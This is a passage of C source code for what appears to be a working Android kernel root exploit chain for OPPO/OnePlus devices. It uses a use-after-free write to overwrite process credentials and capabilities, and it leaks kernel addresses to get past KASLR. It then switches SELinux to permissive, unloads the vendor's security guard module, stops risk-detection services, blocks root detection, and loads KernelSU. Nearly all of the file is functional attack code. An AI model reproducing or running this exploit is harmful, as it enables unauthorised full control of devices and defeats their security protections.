                       strstr(rb, "risk:0") ? "完成" : "失败（不影响提权结果）");
            fflush(stdout);
        }
    }
}

static int chain_fast(int pid, unsigned long long cred) {
    unsigned lo = 0, hi = 0;
    unsigned long long slide, st;
    long t0 = now_ms();
    int fd;
    const char *mpkg = manager_pkg();
    const char *kmi = getenv("PYB110_KMI");

    if (!kmi || !*kmi)
        kmi = "android17-6.18";

    run_tool("/system/bin/sh", "-c",
             "am force-stop com.oplus.exsystemservice; "
             "am force-stop com.oplus.securitypermission");
    patch_agent(pid, cred, late_only ? 1 : 0, 1);
    if (leak_word(2286, &lo) < 0)
        return -1;
    usleep(200000);
    if (leak_word(2287, &hi) < 0)
        return -1;
    slide = (((unsigned long long)hi << 32) | lo) - LINK_ADD_WORKER;
    st = LINK_SELINUX_STATE + slide;
    UHIDROOT_LOG("[f] slide=%#llx st=%#llx\n", slide, st);
    if (try_permissive(st) < 0) {
        UHIDROOT_LOG("[f] permissive failed\n");
        return -1;
    }
    {
        char v = 0;

        for (int i = 0; i < 6; i++) {
            file_first_char("/sys/fs/selinux/mls", &v);
            if (v == '1')
                break;
            uaf_write_once(st + 1, 1024, 0);
        }
        file_first_char("/sys/fs/selinux/mls", &v);
        UHIDROOT_LOG("[f] permissive=%ldms mls=%c\n", now_ms() - t0, v ? v : '?');
    }
    {
        int afd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);

        if (afd >= 0) {
            const char *c = "unloadguard\nreloadpolicy\n";

            if (write(afd, c, strlen(c)) < 0) { /* ignore */ }
            close(afd);
        }
    }
    run_tool("/system/bin/sh", "-c",
             "am force-stop com.oplus.securitypermission; "
             "am force-stop com.oplus.exsystemservice");
    for (int i = 0; i < 400; i++) {
        if (file_contains("/data/local/tmp/agent.res", "RELOADPOLICY wr=2315154"))
            break;
        usleep(50000);
    }
    UHIDROOT_LOG("[f] guard_left2=%d reloadpolicy=%d %ldms\n",
           modules_have("oplus_secure_guard_new"),
           file_contains("/data/local/tmp/agent.res", "RELOADPOLICY wr=2315154"),
           now_ms() - t0);
    if (g_assets_pid > 0) {
        int ast;

        waitpid(g_assets_pid, &ast, 0);
        g_assets_pid = -1;
    }
    yh_pre_ksu_safety();
    if (late_only) {
        /* Test path: ksud late-load relocates and inserts the KO itself.
         * Its kallsyms reader writes kptr_restrict, which SELinux blocks
         * from the shell domain, so re-assert permissive first (the
         * reloadpolicy step above can restore enforcing). */
        for (int i = 0; i < 10; i++) {
            char v = 0;

            file_first_char("/sys/fs/selinux/enforce", &v);
            if (v == '0')
                break;
            uaf_write_once(st + 1, 1024, 0);
            usleep(20000);
        }
        {
            char v = 0;

            file_first_char("/sys/fs/selinux/enforce", &v);
            UHIDROOT_LOG("[f] pre_late enforce=%c\n", v ? v : '?');
        }
        {
            int wf = open("/data/local/tmp/kptr.sh", O_WRONLY | O_CREAT | O_TRUNC, 0755);

            if (wf >= 0) {
                const char *sh =
                    "echo kptr=$(cat /proc/sys/kernel/kptr_restrict)\n"
                    "ls -l /proc/sys/kernel/kptr_restrict\n"
                    "echo 1 > /proc/sys/kernel/kptr_restrict; echo wr=$?\n"
                    "echo kptr2=$(cat /proc/sys/kernel/kptr_restrict)\n"
                    "head -1 /proc/kallsyms\n"
                    "grep -E 'CapEff|Uid' /proc/self/status\n"
                    "cat /proc/self/attr/current\n";

                if (write(wf, sh, strlen(sh)) < 0) { /* ignore */ }
                close(wf);
            }
            fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
            if (fd >= 0) {
                const char *c = "run /system/bin/sh /data/local/tmp/kptr.sh\n";

                if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
                close(fd);
            }
            usleep(700000);
            {
                static char rb[4096];
                int rfd = open("/data/local/tmp/agent.res", O_RDONLY);
                ssize_t rn = rfd >= 0 ? read(rfd, rb, sizeof(rb) - 1) : -1;
                size_t len;

                if (rfd >= 0)
                    close(rfd);
                if (rn > 0) {
                    rb[rn] = 0;
                    len = (size_t)rn;
                    UHIDROOT_LOG("[f] kptr_probe:\n%s\n",
                           len > 1600 ? rb + len - 1600 : rb);
                }
            }
        }
        if (resolve_manager_ksud() == 0) {
            char lc[1400];

            snprintf(lc, sizeof(lc),
                     "run %s late-load --kmi %s --allow-shell --package-name %s\n",
                     g_ksud_path, kmi, mpkg);
            fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
            if (fd >= 0) {
                if (write(fd, lc, strlen(lc)) < 0) { /* ignore */ }
                close(fd);
            }
            UHIDROOT_LOG("[f] late_load_self=%s\n", lc);
        }
    } else {
        /* kptr_restrict=2 blocks ksud's kallsyms relocation, so the agent
         * loads the KO itself with the pre-bound symbol table. */
        fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
        if (fd >= 0) {
            char c[64];
            int n = snprintf(c, sizeof(c), "loadksu %#llx allow_shell=1\n", slide);

            if (write(fd, c, (size_t)n) < 0) { /* ignore */ }
            close(fd);
        }
    }
    for (int i = 0; i < (late_only ? 600 : 200); i++) {
        if (modules_live("kernelsu"))
            break;
        if (kill(pid, 0) != 0)
            break;
        usleep(50000);
    }
    {
        char v = 0;

        file_first_char("/sys/fs/selinux/enforce", &v);
        UHIDROOT_LOG("[f] module_live=%d enforce=%c total=%ldms\n",
               modules_live("kernelsu"), v ? v : '?', now_ms() - t0);
    }
    /* Userspace half of the 98260 load path: with the module already live,
     * ksud's late-load skips its kallsyms-based KO relocation and only
     * installs ksud, applies features and restarts the manager.  Run it
     * through debug su so the daemon inherits the ksu domain.
     * /data/adb gets o+x: sucompat answers stat/access for /system/bin/su
     * by pointing at /data/adb/ksud, but access(2) checks the real uid, so
     * a 0700 /data/adb makes mksh's PATH search fail before execve. */
    if (modules_live("kernelsu") && resolve_manager_ksud() == 0) {
        char sc[1600], out[4096];
        int old_mgr = manager_pid();

        snprintf(sc, sizeof(sc),
                 "printf '%s late-load --kmi %s --allow-shell --package-name %s 2>&1\\nchmod 711 /data/adb\\n%s debug mark refresh 2>&1\\n' | '%s' debug su 2>&1 | tail -6",
                 g_ksud_path, kmi, mpkg, g_ksud_path, g_ksud_path);
        out[0] = 0;
        if (run_capture((char *[]){ (char *)"/system/bin/sh", (char *)"-c", sc, NULL },
                        out, sizeof(out)) == 0) {
            char *nl = strchr(out, '\n');

            if (nl)
                *nl = 0;
            UHIDROOT_LOG("[f] late_load=%.400s\n", out);
        }
        launch_manager();
        for (int i = 0; i < 200; i++) {
            int np = manager_pid();

            if (np > 0 && np != old_mgr)
                break;
            /* The late-load daemon force-stops the manager at the end of its
             * own run, which can kill the instance we just started. */
            if (i % 20 == 19)
                launch_manager();
            usleep(100000);
        }
        UHIDROOT_LOG("[f] late_load_done mgr=%d->%d %ldms\n", old_mgr, manager_pid(),
               now_ms() - t0);
        snprintf(sc, sizeof(sc), "timeout 8 sh -c 'su -c id 2>&1'");
        out[0] = 0;
        if (run_capture((char *[]){ (char *)"/system/bin/sh", (char *)"-c", sc, NULL },
                        out, sizeof(out)) == 0) {
            char *nl = strchr(out, '\n');

            if (nl)
                *nl = 0;
            UHIDROOT_LOG("[f] su_check=%.200s\n", out);
        }
        if (verbose) {
            int wf = open("/data/local/tmp/diag.sh", O_WRONLY | O_CREAT | O_TRUNC, 0755);

            if (wf >= 0) {
                const char *sh =
                    "id\n"
                    "cat /proc/self/attr/current\n"
                    "ls -ldZ /data/adb /data/adb/ksud 2>&1\n"
                    "cat /sys/fs/selinux/enforce\n"
                    "echo ---DMESG---\n"
                    "dmesg | grep -E 'sys_execve|su->ksud|escape_with_root|open ksud|sucompat|install su' | tail -25 2>&1\n";

                if (write(wf, sh, strlen(sh)) < 0) { /* ignore */ }
                close(wf);
            }
            snprintf(sc, sizeof(sc),
                     "printf 'sh /data/local/tmp/diag.sh 2>&1\\n' | '%s' debug su 2>&1 | tail -40",
                     g_ksud_path);
            out[0] = 0;
            if (run_capture((char *[]){ (char *)"/system/bin/sh", (char *)"-c", sc, NULL },
                            out, sizeof(out)) == 0) {
                UHIDROOT_LOG("[f] diag:\n%.2000s\n", out);
            }
        }
    }
    if (modules_live("kernelsu")) {
        pid_t pp = fork();

        if (pp == 0) {
            char script[1400];

            setsid();
            if (g_ksud_path[0]) {
                snprintf(script, sizeof(script),
                         "printf \"%s sepolicy patch 'permissive hal_audio_default'\\n\" | '%s' debug su",
                         g_ksud_path, g_ksud_path);
                run_tool("/system/bin/sh", "-c", script);
                {
                    int wf = open("/data/local/tmp/post.sh", O_WRONLY | O_CREAT | O_TRUNC, 0755);

                    if (wf >= 0) {
                        const char *sh =
                            "setprop persist.sys.oost.system_root_detection_blocked 1\n"
                            "service list | grep color_screenshot\n";

                        if (write(wf, sh, strlen(sh)) < 0) { /* ignore */ }
                        close(wf);
                    }
                }
                snprintf(script, sizeof(script),
                         "printf 'sh /data/local/tmp/post.sh\\n' | '%s' debug su 2>&1 | tail -8",
                         g_ksud_path);
                run_tool("/system/bin/sh", "-c", script);
                UHIDROOT_LOG("[f] root_post done %ldms guard_left=%d\n",
                       now_ms() - t0, modules_have("oplus_secure_guard_new"));
            }
            _exit(0);
        }
        UHIDROOT_LOG("[f] post detached=%d\n", (int)pp);
    }
    return modules_live("kernelsu") ? 0 : -1;
}

static int chain_all(int pid, unsigned long long cred) {
    unsigned lo = 0, hi = 0;
    unsigned long long slide, st;
    long t0 = now_ms();
    int fd;

    patch_agent(pid, cred, 1, 1);
    {
        fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
        if (fd >= 0) {
            const char *c = "unloadguard\n";

            if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
            close(fd);
        }
        for (int i = 0; i < 30; i++) {
            if (file_contains("/data/local/tmp/agent.res",
                              "UNLOADGUARD oplus_secure_guard_new rc="))
                break;
            usleep(100000);
        }
        {
            char rb[4096];
            int rfd = open("/data/local/tmp/agent.res", O_RDONLY);
            ssize_t rn = rfd >= 0 ? read(rfd, rb, sizeof(rb) - 1) : -1;

            if (rfd >= 0)
                close(rfd);
            if (rn > 0) {
                char *p2;

                rb[rn] = 0;
                p2 = strstr(rb, "UNLOADGUARD oplus_secure_guard_new");
                if (p2) {
                    char *nl = strchr(p2, '\n');

                    if (nl)
                        *nl = 0;
                    UHIDROOT_LOG("[a] %s\n", p2);
                } else {
                    UHIDROOT_LOG("[a] unloadguard: no marker\n");
                }
            }
        }
    }
    if (leak_word(2286, &lo) < 0)
        return -1;
    usleep(600000);
    if (leak_word(2287, &hi) < 0)
        return -1;
    slide = (((unsigned long long)hi << 32) | lo) - LINK_ADD_WORKER;
    st = LINK_SELINUX_STATE + slide;
    UHIDROOT_LOG("[a] slide=%#llx selinux_state=%#llx\n", slide, st);
    if (try_permissive(st) < 0) {
        UHIDROOT_LOG("[a] permissive failed\n");
        return -1;
    }
    UHIDROOT_LOG("[a] permissive ok %ldms\n", now_ms() - t0);
    if (try_initialized(st) < 0) {
        UHIDROOT_LOG("[a] initialized failed\n");
        return -1;
    }
    UHIDROOT_LOG("[a] initialized ok %ldms\n", now_ms() - t0);
    if (exec_test)
        patch_full_caps(pid, cred);
    fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
    if (fd >= 0) {
        const char *c = "stoprisk\n";

        if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
        close(fd);
    }
    {
        int ok = 0;
        char zbuf[256];

        for (int i = 0; i < 50; i++) {
            char *argv[] = { (char *)"/system/bin/getprop",
                             (char *)"init.svc.riskdetect", NULL };

            run_capture(argv, zbuf, sizeof(zbuf));
            if (strstr(zbuf, "stopped")) {
                ok = 1;
                break;
            }
            usleep(100000);
        }
        UHIDROOT_LOG("[a] stoprisk=%d %ldms\n", ok, now_ms() - t0);
    }
    if (exec_test) {
        fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
        if (fd >= 0) {
            const char *c = "run /data/local/tmp/capdump\n";

            if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
            close(fd);
        }
        for (int i = 0; i < 50; i++) {
            if (file_contains("/data/local/tmp/agent.res", "capget rc="))
                break;
            usleep(100000);
        }
        {
            char rb[8192];
            int rfd = open("/data/local/tmp/agent.res", O_RDONLY);
            ssize_t rn = rfd >= 0 ? read(rfd, rb, sizeof(rb) - 1) : -1;

            if (rfd >= 0)
                close(rfd);
            if (rn > 0) {
                char *p2;

                rb[rn] = 0;
                p2 = strstr(rb, "capget rc=");
                if (p2) {
                    char *nl = strchr(p2, '\n');

                    if (nl)
                        *nl = 0;
                    UHIDROOT_LOG("[x] %s\n", p2);
                }
            }
        }
    }
    fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
    if (fd >= 0) {
        const char *c = "reloadpolicy\n";

        if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
        close(fd);
    }
    for (int i = 0; i < 450; i++) {
        if (file_contains("/data/local/tmp/agent.res", "RELOADPOLICY wr="))
            break;
        usleep(100000);
    }
    UHIDROOT_LOG("[a] reloadpolicy=%d %ldms\n",
           file_contains("/data/local/tmp/agent.res", "RELOADPOLICY wr="),
           now_ms() - t0);
    {
        int pf = open("/data/local/tmp/policy.bin", O_WRONLY | O_CREAT | O_TRUNC, 0666);

        if (pf >= 0)
            close(pf);
        chmod("/data/local/tmp/policy.bin", 0666);
        fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
        if (fd >= 0) {
            const char *c = "dumppolicy /data/local/tmp/policy.bin\n";

            if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
            close(fd);
        }
        for (int i = 0; i < 50; i++) {
            if (file_contains("/data/local/tmp/agent.res", "DUMPPOLICY wr="))
                break;
            usleep(100000);
        }
        UHIDROOT_LOG("[f] dumppolicy=%d %ldms\n",
               file_contains("/data/local/tmp/agent.res", "DUMPPOLICY wr="),
               now_ms() - t0);
    }
    fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
    if (fd >= 0) {
        const char *c = "reloadpolicy\n";

        if (write(fd, c, strlen(c)) < 0) { /* ignore */ }
        close(fd);
    }
    for (int i = 0; i < 400; i++) {
        if (file_contains("/data/local/tmp/agent.res", "RELOADPOLICY wr=2315154"))
            break;
        usleep(100000);
    }
    UHIDROOT_LOG("[f] reloadpolicy=%d %ldms\n",
           file_contains("/data/local/tmp/agent.res", "RELOADPOLICY wr=2315154"),
           now_ms() - t0);
    fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);
    if (fd >= 0) {
        char c[64];
        int n = snprintf(c, sizeof(c), "loadksu %#llx allow_shell=1\n", slide);

        if (write(fd, c, (size_t)n) < 0) { /* ignore */ }
        close(fd);
    }
    for (int i = 0; i < 120; i++) {
        char v = 0;

        if (file_first_char("/sys/fs/selinux/enforce", &v) == 0 && v == '1' &&
            modules_live("kernelsu"))
            break;
        if (kill(pid, 0) != 0)
            break;
        usleep(100000);
    }
    {
        char v = 0;

        file_first_char("/sys/fs/selinux/enforce", &v);
        UHIDROOT_LOG("[a] module_live=%d enforce=%c total=%ldms\n",
               modules_live("kernelsu"), v ? v : '?', now_ms() - t0);
    }
    return modules_live("kernelsu") ? 0 : -1;
}

static int read_status_fields(int pid, int *euid, int *fsuid,
                              unsigned long long *capeff, int *uid0) {
    char path[64], buf[4096];
    int fd;
    ssize_t n;
    char *line;

    snprintf(path, sizeof(path), "/proc/%d/status", pid);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    for (line = strtok(buf, "\n"); line; line = strtok(NULL, "\n")) {
        unsigned a, b, c, d;

        if (sscanf(line, "Uid: %u %u %u %u", &a, &b, &c, &d) == 4) {
            *uid0 = a == 0;
            *euid = (int)b;
            *fsuid = (int)d;
        } else if (!strncmp(line, "CapEff:", 7)) {
            unsigned long long v = 0;

            sscanf(line + 7, "%llx", &v);
            *capeff = v;
        }
    }
    return 0;
}


static void patch_full_caps(int pid, unsigned long long cred) {
    long spray = 1024;

        unsigned long long ti = cred + 0x32, tp = cred + 0x3a,
                           tb = cred + 0x4a, ta = cred + 0x52;
        int li = 0, lp = 0, lb = 0, la = 0;

        for (int r = 0; r < 12 && !(li && lp && lb && la); r++) {
            char b[4096];
            char path[64];
            int fd;
            ssize_t n;
            char *line;

            if (!li)
                uaf_write_once(ti, spray, 0);
            if (!lp)
                uaf_write_once(tp, spray, 0);
            if (!lb)
                uaf_write_once(tb, spray, 0);
            if (!la && lp)
                uaf_write_once(ta, spray, 0);
            snprintf(path, sizeof(path), "/proc/%d/status", pid);
            fd = open(path, O_RDONLY);
            if (fd < 0)
                break;
            n = read(fd, b, sizeof(b) - 1);
            close(fd);
            if (n <= 0)
                break;
            b[n] = 0;
            for (line = strtok(b, "\n"); line; line = strtok(NULL, "\n")) {
                unsigned long long v = 0;

                if (!strncmp(line, "CapInh:", 7) &&
                    sscanf(line + 7, "%llx", &v) == 1)
                    li = v == 0x0e00050000ULL;
                else if (!strncmp(line, "CapPrm:", 7) &&
                         sscanf(line + 7, "%llx", &v) == 1)
                    lp = v == 0x0e00050000ULL;
                else if (!strncmp(line, "CapBnd:", 7) &&
                         sscanf(line + 7, "%llx", &v) == 1)
                    lb = v == 0x0e00050000ULL;
                else if (!strncmp(line, "CapAmb:", 7) &&
                         sscanf(line + 7, "%llx", &v) == 1)
                    la = v == 0x0e00050000ULL;
            }
            UHIDROOT_LOG("[p] caps r%d inh=%d prm=%d bnd=%d amb=%d\n",
                   r, li, lp, lb, la);
        }
}

static void patch_agent(int pid, unsigned long long cred, int want_root,
                        int want_caps) {
    unsigned long long tu = cred + 0x8, te = cred + 0x14, tf = cred + 0x20,
                       tc = cred + 0x42;
    int lu = 0, le = 0, lf = 0, lc = 0;
    long spray = 1024;
    long t_all = now_ms();
    int done;

    for (int r = 0; r < 10; r++) {
        long t0 = now_ms();
        int euid = -1, fsuid = -1;
        unsigned long long cap = 0;

        if (kill(pid, 0) != 0) {
            UHIDROOT_LOG("[p] agent %d is gone, abort\n", pid);
            return;
        }
        /* Read first: the child inherits its cap set, and the tc write is a
         * 6.12-layout leftover that would clobber the 6.18 cap_effective. */
        if (read_status_fields(pid, &euid, &fsuid, &cap, &lu) == 0) {
            le = euid == 0;
            lf = fsuid == 0;
            lc = cap == 0x0e00050000ULL;
        }
        done = (!want_root || (lu && le)) && (!want_caps || (lf && lc));
        UHIDROOT_LOG("[p] round %d %ldms uid=%d euid=%d fsuid=%d cap=%#llx\n",
               r, now_ms() - t0, lu, euid, fsuid, cap);
        if (done)
            break;
        if (want_root && !lu)
            uaf_write_once(tu, spray, 1);
        if (want_root && !le)
            uaf_write_once(te, spray, 0);
        if (want_caps && !lf)
            uaf_write_once(tf, spray, 1);
        if (want_caps && !lc)
            uaf_write_once(tc, spray, 0);
        spray = 4096;
    }
    UHIDROOT_LOG("[p] patch total %ldms uid=%d euid=%d fsuid=%d cap=%d\n",
           now_ms() - t_all, lu, le, lf, lc);
}

struct shstate {
    int pid;
    volatile int stop;
    struct scan_res res;
    unsigned long reads, unaligned, rmin, rmax;
};

static void merge_res(struct scan_res *dst, const struct scan_res *src) {
    dst->pid_hits += src->pid_hits;
    dst->cred_any += src->cred_any;
    dst->cache_any += src->cache_any;
    for (int k = 0; k < src->navc && dst->navc < 4; k++)
        dst->avc[dst->navc++] = src->avc[k];
    dst->cred_hits += src->cred_hits;
    dst->blob_hits += src->blob_hits;
    for (int k = 0; k < src->ncreds && dst->ncreds < 8; k++) {
        int dup = 0;

        for (int m = 0; m < dst->ncreds; m++)
            if (dst->creds[m] == src->creds[k])
                dup = 1;
        if (!dup)
            dst->creds[dst->ncreds++] = src->creds[k];
    }
    for (int k = 0; k < src->npairs && dst->npairs < 8; k++) {
        dst->pair_cred[dst->npairs] = src->pair_cred[k];
        dst->pair_blob[dst->npairs] = src->pair_blob[k];
        dst->npairs++;
    }
    for (int k = 0; k < src->nhist && dst->nhist < 16; k++) {
        int dup = 0;

        for (int m = 0; m < dst->nhist; m++)
            if (dst->hist[m].type == src->hist[k].type) {
                dst->hist[m].n += src->hist[k].n;
                dup = 1;
            }
        if (!dup) {
            dst->hist[dst->nhist].type = src->hist[k].type;
            dst->hist[dst->nhist].n = src->hist[k].n;
            dst->nhist++;
        }
    }
}

static void reader_loop(struct shstate *sh) {
    static unsigned char buf[8][65536];
    int fds[NCPU];
    char path[128];

    for (int c = 0; c < NCPU; c++) {
        snprintf(path, sizeof(path), TR_PATH "/per_cpu/cpu%d/trace_pipe_raw", c);
        fds[c] = open(path, O_RDONLY | O_NONBLOCK);
    }
    while (!sh->stop) {
        int got = 0;

        for (int c = 0; c < NCPU; c++) {
            for (int rounds = 0; rounds < 16; rounds++) {
                ssize_t n;

                if (fds[c] < 0)
                    break;
                n = read(fds[c], buf[c], sizeof(buf[c]));
                if (n <= 0)
                    break;
                {
                    struct scan_res r;

                    sh->reads++;
                    if ((size_t)n % 4096)
                        sh->unaligned++;
                    if (sh->rmin == 0 || (size_t)n < sh->rmin)
                        sh->rmin = (size_t)n;
                    if ((size_t)n > sh->rmax)
                        sh->rmax = (size_t)n;
                    scan_ring(buf[c], (size_t)n, sh->pid, &r);
                    merge_res(&sh->res, &r);
                }
                got = 1;
            }
        }
        usleep(500);
    }
    for (int c = 0; c < NCPU; c++)
        if (fds[c] >= 0)
            close(fds[c]);
}

int main(int argc, char **argv) {
    struct scan_res res;

    if (argc > 1 && !strcmp(argv[1], "__agent"))
        return agent_main();
    pid_t child, rd;
    int pfd[2];
    struct shstate *sh;
    int chain_rc = -1;

    for (int i = 1; i < argc; i++)
        if (!strcmp(argv[i], "-v"))
            verbose = 1;
        else if (!strcmp(argv[i], "run"))
            engine_run = 1;
        else if (!strcmp(argv[i], "-k"))
            keep_armed = 1;
        else if (!strcmp(argv[i], "-e") && i + 1 < argc)
            exec_path = argv[++i];
        else if (!strcmp(argv[i], "-w") && i + 1 < argc)
            watch_pid = atoi(argv[++i]);
        else if (!strcmp(argv[i], "-c") && i + 1 < argc)
            watch_cmd = argv[++i];
        else if (!strcmp(argv[i], "-p"))
            patch_mode = 1;
        else if (!strcmp(argv[i], "-a"))
            patch_mode = 1, all_mode = 1;
        else if (!strcmp(argv[i], "-x"))
            exec_test = 1;
        else if (!strcmp(argv[i], "-f"))
            fast_mode = 1;
        else if (!strcmp(argv[i], "-L"))
            late_only = 1;
    setvbuf(stdout, NULL, _IONBF, 0);
    if (engine_run) {
        fast_mode = 1;
        patch_mode = 1;
        printf("EXPLOIT=WACOM61821\n");
        wait_boot_completed();
        /* KO extraction takes ~1s; overlap it with the scan and UAF work. */
        g_assets_pid = fork();
        if (g_assets_pid == 0)
            _exit(ensure_assets() == 0 ? 0 : 1);
    }
    if (patch_mode) {
        int fd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);

        if (fd >= 0)
            close(fd);
        if (all_mode || fast_mode) {
            fd = open("/data/local/tmp/agent.res", O_WRONLY | O_TRUNC);
            if (fd >= 0)
                close(fd);
        }
    }

    if (trace_prepare() < 0) {
        UHIDROOT_LOG("[-] trace prepare failed (rss_stat trigger)\n");
        return 2;
    }
    UHIDROOT_LOG("[+] kmem events armed\n");

    if (watch_pid) {
        child = watch_pid;
        pfd[0] = pfd[1] = -1;
    } else {
        if (pipe(pfd) != 0) {
            UHIDROOT_PERROR("pipe");
            return 3;
        }
        child = spawn_gated_child(pfd[0]);
        if (child < 0) {
            UHIDROOT_PERROR("fork");
            return 3;
        }
        close(pfd[0]);
    }

    sh = mmap(NULL, sizeof(*sh), PROT_READ | PROT_WRITE,
              MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (sh == MAP_FAILED)
        return 4;
    memset(sh, 0, sizeof(*sh));
    sh->pid = (int)child;
    rd = fork();
    if (rd == 0) {
        nice(10);
        reader_loop(sh);
        _exit(0);
    }
    if (rd < 0)
        return 3;

    if (watch_pid) {
        if (watch_cmd) {
            int fd = open(watch_file, O_WRONLY | O_TRUNC);

            UHIDROOT_LOG("[*] cmd open=%d", fd);
            if (fd >= 0) {
                ssize_t wn = write(fd, watch_cmd, strlen(watch_cmd));

                UHIDROOT_LOG(" write=%zd errno=%d", wn, errno);
                close(fd);
            }
            UHIDROOT_LOG("\n");
        }
        usleep(1200000);
        if (watch_cmd) {
            char b[64];
            int fd = open(watch_file, O_RDONLY);
            ssize_t n = fd >= 0 ? read(fd, b, sizeof(b) - 1) : -1;

            if (fd >= 0)
                close(fd);
            UHIDROOT_LOG("[*] cmd after: n=%zd\n", n);
        }
    } else {
        if (write(pfd[1], "x", 1) != 1)
            return 3;
        close(pfd[1]);
        usleep(150000);
    }
    sh->stop = 1;
    waitpid(rd, NULL, 0);
    res = sh->res;
    waitpid(child, NULL, WNOHANG);
    UHIDROOT_LOG("[*] child=%d captured pid_hits=%d\n", (int)child, res.pid_hits);

    UHIDROOT_LOG("[*] cache_any=%d cred_any=%d\n", res.cache_any, res.cred_any);
    UHIDROOT_LOG("[*] reads=%lu unaligned=%lu rmin=%lu rmax=%lu\n",
           sh->reads, sh->unaligned, sh->rmin, sh->rmax);
    UHIDROOT_LOG("[*] pid_hits=%d cred_hits=%d blob_hits=%d pairs=%d creds=%d\n",
           res.pid_hits, res.cred_hits, res.blob_hits, res.npairs, res.ncreds);
    for (int i = 0; i < res.nhist; i++)
        UHIDROOT_LOG("[*] type %#x x%d\n", res.hist[i].type, res.hist[i].n);
    for (int i = 0; i < res.ncreds; i++)
        UHIDROOT_LOG("[+] cred[%d]=%#llx\n", i,
               (unsigned long long)res.creds[i]);
    for (int i = 0; i < res.npairs; i++)
        UHIDROOT_LOG("[+] pair[%d] cred=%#llx blob=%#llx\n", i,
               (unsigned long long)res.pair_cred[i],
               (unsigned long long)res.pair_blob[i]);
    for (int i = 0; i < res.navc; i++)
        UHIDROOT_LOG("[+] avc[%d]=%#llx\n", i, res.avc[i]);
    if (!keep_armed)
        trace_cleanup();
    if (fast_mode && res.npairs > 0) {
        int r = chain_fast((int)child, res.pair_cred[0]);

        chain_rc = r;
        UHIDROOT_LOG("[f] fast rc=%d\n", r);
    } else if (all_mode && res.npairs > 0) {
        int r = chain_all((int)child, res.pair_cred[0]);

        (void)r;
        run_tool("/system/bin/pm", "enable", "com.oplus.exsystemservice");
        run_tool("/system/bin/pm", "unstop", "--user 0 com.oplus.exsystemservice");
        if (modules_live("kernelsu"))
            repair_screenshot();
        UHIDROOT_LOG("[a] chain rc=%d screenshot_ok=%d\n", r,
               file_contains("/data/local/tmp/.shotok", "1"));
        run_tool("/system/bin/pm", "unstop", "--user 0 com.oplus.exsystemservice");
    } else if (patch_mode && res.npairs > 0)
        patch_agent((int)child, res.pair_cred[0], 1, 1);
    if (engine_run) {
        int live = modules_live("kernelsu");
        int qfd = open("/data/local/tmp/agent.cmd", O_WRONLY | O_TRUNC);

        if (qfd >= 0) {
            if (write(qfd, "q\n", 2) < 0) { /* ignore */ }
            close(qfd);
        }
        for (int i = 0; i < 20; i++) {
            if (waitpid(child, NULL, WNOHANG) == child)
                break;
            usleep(50000);
        }
        kill(child, SIGKILL);
        waitpid(child, NULL, WNOHANG);
        printf(live ? "MODULE_LOADED\n" : "MODULE_MISSING\n");
        printf("DONE\n");
        return (chain_rc == 0 && live) ? 0 : 1;
    }
    if (watch_pid)
        return res.navc > 0 ? 0 : 7;
    if (res.npairs > 0) {
        UHIDROOT_LOG("[+] HELPER=%d CRED=%#llx\n", (int)child,
               (unsigned long long)res.pair_cred[0]);
        UHIDROOT_LOG("[+] CRED DISCOVERY OK\n");
        return 0;
    }
    UHIDROOT_LOG("[-] no cred/blob pair found\n");
    return 5;
}
